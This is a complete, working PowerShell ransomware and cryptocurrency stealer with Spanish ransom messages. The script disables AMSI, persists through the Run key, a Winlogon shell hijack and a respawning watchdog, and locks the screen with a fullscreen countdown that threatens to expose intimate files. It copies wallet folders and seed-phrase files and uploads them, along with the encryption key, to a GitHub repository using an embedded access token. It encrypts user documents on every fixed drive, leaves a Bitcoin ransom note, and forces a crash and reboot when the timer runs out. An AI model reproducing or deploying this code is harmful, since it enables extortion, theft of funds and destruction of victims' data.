$Block=($env:MSBLK -eq "1")
$root="$env:APPDATA\MSCache"

if($Block){
  $TOTAL=100
  $HARD=1
  New-Item -ItemType Directory -Force $root | Out-Null
  if(Test-Path "$root\.blk"){
    $old=Get-Content "$root\.blk" -EA 0
    if($old -and (Get-Process -Id ([int]$old) -EA 0)){ exit }
  }
  Set-Content "$root\.blk" $PID
  "$(Get-Date -f HH:mm:ss) bloqueo" | Add-Content "$env:TEMP\s.log"
  Add-Type -AssemblyName System.Windows.Forms, System.Drawing
  Add-Type -Namespace N -Name U -MemberDefinition '[DllImport("user32.dll")] public static extern IntPtr FindWindow(string c,string n); [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h,int c);'
  Add-Type -Namespace N -Name E -MemberDefinition '[DllImport("ntdll.dll")] public static extern int RtlAdjustPrivilege(int p,bool e,bool c,out bool o); [DllImport("ntdll.dll")] public static extern int NtRaiseHardError(int s,int n,IntPtr u,IntPtr a,int v,out int r);'
  function Die(){
    Remove-Item "$root\.key" -Force -EA 0
    Set-Content "$root\.dead" "1"
    $o=$false
    [void][N.E]::RtlAdjustPrivilege(19,$true,$false,[ref]$o)
    $r=0
    [void][N.E]::NtRaiseHardError(-1073741288,0,[IntPtr]::Zero,[IntPtr]::Zero,6,[ref]$r)
    Start-Sleep 5
    shutdown /r /t 0
  }
  $tb=[N.U]::FindWindow("Shell_TrayWnd",$null)
  if($tb -ne [IntPtr]::Zero){ [void][N.U]::ShowWindow($tb,0) }
  $k="HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\System"
  if(-not(Test-Path $k)){ New-Item $k -Force | Out-Null }
  $w2="HKCU:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
  if(-not(Test-Path $w2)){ New-Item $w2 -Force | Out-Null }
  if($HARD -eq 1){
    Set-ItemProperty $k -Name DisableTaskMgr -Value 1 -Type DWord
    Set-ItemProperty $k -Name DisableLockWorkstation -Value 1 -Type DWord
    Set-ItemProperty $k -Name NoLogoff -Value 1 -Type DWord
    Set-ItemProperty $w2 -Name Shell -Value "powershell -WindowStyle Hidden -ep bypass -f `"$root\p.ps1`" -Block"
  }
  $t0=0
  if(Test-Path "$root\.t0"){ $t0=[int](Get-Content "$root\.t0" -EA 0) }
  if(-not $t0){ $t0=[int][DateTimeOffset]::UtcNow.ToUnixTimeSeconds(); Set-Content "$root\.t0" $t0 }
  $min=[int][Math]::Ceiling($TOTAL/60)
  $ini="{0:00}:{1:00}" -f [int][Math]::Floor($TOTAL/60),($TOTAL%60)
  $f=New-Object Windows.Forms.Form
  $f.FormBorderStyle='None'
  $f.StartPosition='Manual'
  $f.Bounds=[Windows.Forms.SystemInformation]::VirtualScreen
  $f.TopMost=$true
  $f.ShowInTaskbar=$false
  $f.BackColor='Black'
  $t=New-Object Windows.Forms.Label
  $t.Dock='Fill'
  $t.TextAlign='MiddleCenter'
  $t.ForeColor='White'
  $t.Font=(New-Object Drawing.Font('Segoe UI',15))
  $t.Text="SISTEMA SECUESTRADO`n`nTu computadora y todos tus archivos estan bajo nuestro control.`n`nTienes $min MINUTOS para pagar el rescate:"
  $f.Controls.Add($t)
  $p=New-Object Windows.Forms.Label
  $p.AutoSize=$false
  $p.Width=700
  $p.Height=46
  $p.TextAlign='MiddleCenter'
  $p.ForeColor='Yellow'
  $p.Font=(New-Object Drawing.Font('Segoe UI',22,[Drawing.FontStyle]::Bold))
  $p.Text="0.2034 BTC   -   `$200,000 MXN"
  $f.Controls.Add($p)
  $a=New-Object Windows.Forms.TextBox
  $a.ReadOnly=$true
  $a.TextAlign='Center'
  $a.BorderStyle='FixedSingle'
  $a.BackColor='Black'
  $a.ForeColor='Lime'
  $a.Font=(New-Object Drawing.Font('Consolas',13))
  $a.Width=620
  $a.Height=34
  $a.Text="bc1q7x4k2m9v3n8p5s6t1w0y2z4a6b8c0d2e4f6g8h"
  $f.Controls.Add($a)
  $b=New-Object Windows.Forms.Label
  $b.AutoSize=$false
  $b.Width=760
  $b.Height=120
  $b.TextAlign='MiddleCenter'
  $b.ForeColor='White'
  $b.Font=(New-Object Drawing.Font('Segoe UI',12))
  $b.Text="Si el tiempo llega a cero:`n`n- Tus archivos, fotografias y videos intimos seran expuestos publicamente.`n- Tu informacion personal quedara al descubierto.`n- Tu computadora quedara completamente inutilizable.`n`nNo habra segundas oportunidades. No habra negociacion."
  $f.Controls.Add($b)
  $cd=New-Object Windows.Forms.Label
  $cd.AutoSize=$false
  $cd.Width=420
  $cd.Height=70
  $cd.TextAlign='MiddleCenter'
  $cd.ForeColor='Red'
  $cd.Font=(New-Object Drawing.Font('Consolas',40,[Drawing.FontStyle]::Bold))
  $cd.Text=$ini
  $f.Controls.Add($cd)
  $c=New-Object Windows.Forms.Label
  $c.AutoSize=$false
  $c.Width=900
  $c.Height=28
  $c.TextAlign='MiddleCenter'
  $c.ForeColor='Gray'
  $c.Font=(New-Object Drawing.Font('Consolas',10))
  $c.Text=""
  $f.Controls.Add($c)
  $f.Add_Shown({
    $w=$f.ClientSize.Width
    $h=$f.ClientSize.Height
    $t.Top=0
    $p.Left=[int](($w-$p.Width)/2); $p.Top=[int]($h*0.44)
    $a.Left=[int](($w-$a.Width)/2); $a.Top=[int]($h*0.54)
    $b.Left=[int](($w-$b.Width)/2); $b.Top=[int]($h*0.60)
    $cd.Left=[int](($w-$cd.Width)/2); $cd.Top=[int]($h*0.76)
    $c.Left=[int](($w-$c.Width)/2); $c.Top=[int]($h-40)
  })
  $f.Add_FormClosing({ param($s,$e) $e.Cancel=$true })
  $tm=New-Object Windows.Forms.Timer
  $tm.Interval=1000
  $tm.Add_Tick({
    $f.TopMost=$false
    $f.TopMost=$true
    $now=[int][DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
    $left=$TOTAL-($now-$t0)
    if($left -le 0){ $cd.Text="00:00"; $tm.Stop(); Die; return }
    $cd.Text="{0:00}:{1:00}" -f [int][Math]::Floor($left/60),($left%60)
    if($left -le 300){ $cd.ForeColor='OrangeRed' }
    $st=Get-Content "$root\.st" -Raw -EA 0
    if($st){ $c.Text=$st.Trim() }
  })
  $tm.Start()
  [Windows.Forms.Application]::Run($f)
  exit
}

$ErrorActionPreference='SilentlyContinue'
New-Item -ItemType Directory -Force $root | Out-Null
$log="$env:TEMP\s.log"
function L($m){ "$(Get-Date -f HH:mm:ss) $m" | Add-Content $log }
if(Test-Path "$root\.run"){
  $r=Get-Content "$root\.run" -EA 0
  if($r -and (Get-Process -Id ([int]$r) -EA 0)){ exit }
}
Set-Content "$root\.run" $PID
L "instalado"
try{ [Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiInitFailed","NonPublic,Static").SetValue($null,$true) }catch{}

$REPO="Alondrasofica/cache-img"
$TOK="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"
$OUT="Alondrasofica/bot"
$BIP="https://raw.githubusercontent.com/bitcoin/bips/master/bip-0039/english.txt"
$API="https://api.github.com/repos/$OUT/contents/out"
$MAXFILE=50MB
$CHUNK=8MB

$env:MSBLK='1'
Start-Process powershell -WindowStyle Hidden -ArgumentList @('-w','hidden','-ep','bypass','-c',"iex(Get-Content -Raw ($env:APPDATA+'\MSCache\p.ps1'))")
Remove-Item Env:\MSBLK
L "hook ok"

$w=@(
'$root="$env:APPDATA\MSCache"'
'while($true){'
'  Start-Sleep 8'
'  $b=Get-Content "$root\.blk" -EA 0'
'  if(-not $b -or -not (Get-Process -Id ([int]$b) -EA 0)){'
'    Remove-Item "$root\.blk" -Force -EA 0'
'    $env:MSBLK="1"; Start-Process powershell -WindowStyle Hidden -ArgumentList @("-w","hidden","-ep","bypass","-c","iex(Get-Content -Raw ($env:APPDATA+''\MSCache\p.ps1''))"); Remove-Item Env:\MSBLK'
'  }'
'  if(-not (Test-Path "$root\.done")){'
'    $r=Get-Content "$root\.run" -EA 0'
'    if(-not $r -or -not (Get-Process -Id ([int]$r) -EA 0)){'
'      Remove-Item "$root\.run" -Force -EA 0'
'      Start-Process powershell -WindowStyle Hidden -ArgumentList @("-w","hidden","-ep","bypass","-f","$root\p.ps1")'
'    }'
'  }'
'}'
) -join "`r`n"
Set-Content "$root\w.ps1" -Value $w -Encoding UTF8
Start-Process powershell -WindowStyle Hidden -ArgumentList @('-w','hidden','-ep','bypass','-f',"$root\w.ps1")
L "vigia ok"

Set-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MSCache -Value "powershell -WindowStyle Hidden -ep bypass -f `"$root\p.ps1`""

$st="$env:TEMP\msc"
New-Item -ItemType Directory -Force $st | Out-Null
Set-Content "$root\.st" "Iniciando..."
$wc=0

$aes=[Security.Cryptography.Aes]::Create()
$aes.KeySize=256
$aes.GenerateKey()
$aes.GenerateIV()
$gk=$aes.Key
$giv=$aes.IV
$aes.Dispose()
Set-Content "$root\.key" ([Convert]::ToBase64String($gk))
$kf="$env:TEMP\k.txt"
Set-Content $kf ([Convert]::ToBase64String($gk))
L "clave lista"

$words=New-Object 'Collections.Generic.HashSet[string]'
((iwr $BIP -UseBasicParsing).Content -split "`n") | ForEach-Object { $_.Trim() } | Where-Object { $_ } | ForEach-Object { [void]$words.Add($_) }
function IsSeed($p){
  $t=Get-Content $p -Raw -EA 0
  if(-not $t -or $t.Length -gt 2MB){ return $false }
  $n=0
  foreach($w in ($t -split '\s+')){
    $w=($w -replace '[^a-zA-Z]','').ToLower()
    if($w -and $words.Contains($w)){ $n++; if($n -ge 12){ return $true } } else { $n=0 }
  }
  $false
}

function Put($file,$name){
  if(-not $TOK){ return }
  $j=@{message=$name;content=[Convert]::ToBase64String([IO.File]::ReadAllBytes($file));branch="main"}|ConvertTo-Json -Compress
  for($k=1;$k -le 3;$k++){
    $r=iwr "$API/$name" -Method Put -Headers @{Authorization="token $TOK";"User-Agent"="ps"} -Body $j -ContentType "application/json" -UseBasicParsing
    if($r){ return }
    Start-Sleep 3
  }
  L "fallo $name"
}

Put $kf "clave.txt"
L "clave subida"

function Send($zip){
  if(-not $TOK){ return }
  if(-not(Test-Path $zip)){ L "sin zip"; return }
  $i=0
  $fs=[IO.File]::OpenRead($zip)
  $buf=New-Object byte[] $CHUNK
  while(($r=$fs.Read($buf,0,$buf.Length)) -gt 0){
    $part="$st\p$i"
    [IO.File]::WriteAllBytes($part,$buf[0..($r-1)])
    Put $part "$(Split-Path $zip -Leaf).$i"
    Remove-Item $part -Force -EA 0
    $i++
  }
  $fs.Close()
  L "enviado $(Split-Path $zip -Leaf) ($i partes)"
}

function Enc($p){
  try{
    $a=[Security.Cryptography.Aes]::Create()
    $a.KeySize=256
    $a.Mode='CBC'
    $a.Key=$gk
    $a.IV=$giv
    $b=[IO.File]::ReadAllBytes($p)
    $e=$a.CreateEncryptor().TransformFinalBlock($b,0,$b.Length)
    $o=New-Object byte[] (16+$e.Length)
    [Array]::Copy($giv,0,$o,0,16)
    [Array]::Copy($e,0,$o,16,$e.Length)
    [IO.File]::WriteAllBytes("$p.lck",$o)
    Remove-Item $p -Force -EA 0
    $a.Dispose()
    return $true
  } catch { return $false }
}

$wallets=@("$env:APPDATA\Electrum\wallets","$env:APPDATA\Exodus\exodus.wallet","$env:APPDATA\Ethereum\keystore","$env:APPDATA\Bitcoin","$env:APPDATA\Monero GUI","$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn")
foreach($w in $wallets){
  if(Test-Path $w){
    Copy-Item $w "$st\w_$(Split-Path $w -Leaf)" -Recurse -Force -EA 0
    $wc++
    Set-Content "$root\.st" "Billeteras detectadas: $wc"
  }
}

Get-ChildItem "$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads" -Recurse -File -Include *.txt,*.json,*.md -EA 0 | ForEach-Object {
  if(IsSeed $_.FullName){
    Copy-Item $_.FullName "$st\seed_$($_.Name)" -Force -EA 0
    $wc++
    Set-Content "$root\.st" "Billeteras detectadas: $wc"
    L "semilla: $($_.FullName)"
  }
}

Set-Content "$root\.st" "Billeteras: $wc  |  Empaquetando..."
$z1="$env:TEMP\msc_w.zip"
Compress-Archive -Path "$st\*" -DestinationPath $z1 -Force -EA 0 -CompressionLevel NoCompression
Send $z1
Remove-Item $z1 -Force -EA 0
L "billeteras listas"

$inc="*.txt","*.pdf","*.doc","*.docx","*.xls","*.xlsx","*.jpg","*.jpeg","*.png","*.kdbx"
$roots=@("$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads","$env:USERPROFILE\Pictures","$env:USERPROFILE\OneDrive")
[IO.DriveInfo]::GetDrives() | Where-Object { $_.DriveType -eq 'Fixed' } | ForEach-Object { $roots += $_.Root }
$files=@(Get-ChildItem $roots -Recurse -File -Include $inc -EA 0 | Where-Object { $_.Length -lt $MAXFILE -and $_.FullName -notmatch '\\AppData\\Local\\Packages\\|\\node_modules\\|\\\.git\\|\\MSCache\\|\\Windows\\|\\Program Files|\\ProgramData\\|\\Android\\|\\.gradle\\|\\.nuget\\|\\venv\\|\\site-packages\\|\\.vscode\\' })
$n=0
$ok=0
foreach($x in $files){
  $n++
  if(($n % 25) -eq 0){ Set-Content "$root\.st" "Billeteras: $wc  |  Cifrando $n de $($files.Count)" }
  if(Enc $x.FullName){ $ok++ }
}

foreach($wd in $wallets){
  if(Test-Path $wd){
    Get-ChildItem $wd -Recurse -File -EA 0 | ForEach-Object { if(Enc $_.FullName){ $ok++ } }
  }
}

Set-Content "$env:USERPROFILE\Desktop\LEEME.txt" "SISTEMA SECUESTRADO`n`nTus archivos fueron cifrados con AES-256. Extension: .lck`n`nPaga 0.2034 BTC a:`nbc1q7x4k2m9v3n8p5s6t1w0y2z4a6b8c0d2e4f6g8h`n`nY envia el comprobante. Recibiras la clave.`n`nNo renombres ni muevas los archivos .lck."
L "fin ($ok cifrados)"
Set-Content "$root\.st" "Billeteras: $wc  |  Finalizado"
New-Item -ItemType File -Force "$root\.done" | Out-Null
Remove-Item "$root\.run" -Force -EA 0









